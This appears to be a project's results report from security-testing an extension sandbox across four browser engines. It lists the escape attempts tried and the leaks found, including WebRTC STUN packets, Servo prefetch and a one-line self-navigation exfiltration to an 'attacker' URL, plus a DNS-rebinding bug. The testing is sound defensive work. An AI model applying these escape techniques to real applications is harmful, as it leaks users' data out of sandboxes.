# Results: extension sandbox spike

Run on 2026-12-22 in a Linux cloud container. Full per-test table: `results/matrix.md`; per-engine details with what each engine said: `results/<engine>.json`.

| Engine | Version | How |
|---|---|---|
| Chromium | HeadlessChrome 159.0.8154.112 | Playwright |
| WebKitGTK | 2.52.6 (the engine `wry` uses on Linux) | `webkitgtk.py` under Xvfb |
| WebView2 | Edge 159 on Windows (the owner's machine, 2026-12-22) | `host-wry` window through `run.mjs cmd` |
| Servo | 0.9.0-e6a7c8e27 nightly (same release line as `rustytavern-servo`, which pins `servo = "=0.9.0"`) | `servoshell -z` |

## Verdict

**The proposed sandbox holds.** Extension code in a worker inside a `sandbox="allow-scripts"` frame with a strict CSP leaked nothing in any engine:

| Mode | Chromium | WebView2 | WebKitGTK | Servo |
|---|---|---|---|---|
| `worker` (blob: loader) | 38 held, 0 leaks | 38 held, 0 leaks | 36 held, 0 leaks | does not start: Servo refuses `blob:` in opaque-origin documents (fails closed) |
| `worker-data` (data: loader) | 38 held, 0 leaks | 38 held, 0 leaks | 36 held, 0 leaks | 38 held, 0 leaks |
| `frame` (raw DOM, strict CSP) | **WebRTC leak** | **WebRTC leak** | 0 leaks | **prefetch and navigation leaks** |
| `frame-nocsp` (attribute only) | 16 leaks | 16 leaks | 15 leaks | 15 leaks |
| `header-only` (CSP header only) | isolated | isolated | isolated | isolated |

"Held" counts tests the boundary stopped. The remaining rows of each mode are "n/a" (DOM attacks in a worker) or "open": allowed by design and crossing nothing (a granted `net.fetch`; in WebKitGTK also a throwaway Cache API store and WebAssembly without `'wasm-unsafe-eval'`).

## What was attacked

From inside the extension (`public/attacks.js`), judged by what reached the attacker's server or the honeypot API, not by what the extension claimed:

- **Network exits:** `fetch` (cors and no-cors), XHR, WebSocket, EventSource, `sendBeacon`, `importScripts`, dynamic `import()`, a worker from a remote URL, nested `blob:` and `data:` workers, `<img>`, CSS `url()`, `<link rel=prefetch|stylesheet>`, child iframe, `<object>`, `<audio>`, form submit, `window.open`, `<a ping>`, WebRTC STUN, navigating itself, a sibling frame or the top window.
- **App data:** reading the app API with credentials, blind no-cors GET, simple POST without `x-rt-csrf`, POST with it (preflight), `<script src=/api/...>` (XSSI), the parent's DOM, `top.location`, the parent's `localStorage`, `window.opener`.
- **Storage:** cookies, `localStorage`, `sessionStorage`, IndexedDB, Cache API, service worker registration.
- **Other extensions:** `BroadcastChannel`, navigating a sibling frame, racing the host to hand a fake init (with the attacker's own port) to an extension frame that is still loading.
- **The host protocol:** calls without the permission, unknown methods, a denied network host, malformed messages (strings, arrays, fractional and huge ids, non-string method names, `ArrayBuffer` params), prototype pollution (`__proto__` and `constructor.prototype` keys), an 8 MiB string, HTML in a toast, 3000 calls in a burst, forged calls posted to the app window, forged init posted to the frame's bootstrap from the worker.
- **Denial of service:** an endless loop in the worker; a 2 s loop in a frame document.

## Findings

1. **Worker mode is the only mode that held everywhere.** A frame document that runs extension code has exits that CSP does not cover:
   - Chromium: `RTCPeerConnection` sends STUN packets to any host and port, CSP or not (3 packets reached the canary).
   - Servo 0.9: `<link rel=prefetch>` ignores `default-src 'none'`, and the app page's `frame-src 'self'` is not applied when the frame navigates itself, so `location = 'https://attacker/?data=...'` works. Chromium and WebKitGTK block that navigation through the app page's `frame-src`.
   - Deleting `RTCPeerConnection` from the frame's globals would not help: a same-origin `about:blank` child frame brings a fresh copy.
   So the raw-DOM escape hatch cannot be offered to sandboxed extensions with a network promise. The owner decided on 2026-12-22: only trusted extensions get their own DOM.
2. **The sandbox attribute alone protects app data in all three engines** (`frame-nocsp`): no DOM, storage or cookie access, app API responses unreadable, no write applied. But it leaks to the network freely, so the CSP is required, not optional.
3. **The CSP `sandbox` header alone isolates too** (`header-only`), so opening the frame URL directly gives an opaque origin, not the app's.
4. **Servo 0.9 quirks**, all failing closed, all worked around:
   - `blob:` URLs cannot be loaded from an opaque-origin document ("Blocked as mixed content"), for workers and scripts. A `data:` URL worker works and inherits the frame's CSP (`fetch` and `eval` blocked).
   - `frame-ancestors 'self'` refuses every parent of a sandboxed frame. Spelling out the app's origin works.
5. **Workers inherit the frame's CSP** for `blob:` and `data:` URLs in all three engines, including nested workers. This is what makes worker mode work; it is the first thing to re-check after an engine upgrade.
6. **Every request from an opaque-origin frame carried `Origin: null`** (Chromium honeypot log). The real server answers such requests; it relies on CORS to keep the answers unreadable. Refusing `Origin: null` on `/api` would add a second layer.
7. **Busy extensions:** a worker loop was stopped by the host watchdog after 3.0 s in every engine, with the app's thread delayed by at most 3 ms. A 2 s loop in a frame document delayed the app by at most 4 ms in all three engines.
8. **Outside the sandbox:** in local mode the real server (built from main e7d774d) answered `/api` under any `Host` header, so DNS rebinding gave a website the passwordless account. Fixed in its own PR.

## Gaps and caveats

WebView2 matched Chromium on every verdict in all five modes (a worker loop delayed the app's thread by at most 14 ms before the watchdog stopped it).

- **Not run:** WKWebView and Safari (macOS, iOS), Firefox, Android Chrome, the actual `rustytavern-servo` window. Android Chrome is Chromium; WKWebView shares WebCore with WebKitGTK; but platform glue (custom protocols, webview permission handling) can differ. `docs/checkpoints.md` has the remaining runs.
- **WebKitGTK frame mode stopped early:** after `window.open`, WebKitGTK fired a second `load` on the attacker's frame. Nothing reached the canary; the host stopped the frame as designed, so the anchor-ping, sibling-navigation and top-navigation attempts did not run there. They ran and held in Chromium and Servo, and do not apply to worker mode.
- **Headless engines.** Chromium ran headless and Servo with `-z`; WebKitGTK ran in a real (virtual) X window.
- **Spectre-class attacks, memory exhaustion and DNS prefetch exfiltration** were not tested (see `docs/extension-sandbox.md`, Residual risks).
- The honeypot copies the real server's auth behavior; only the `Host` check and the absence of CORS headers were also checked against the real binary.
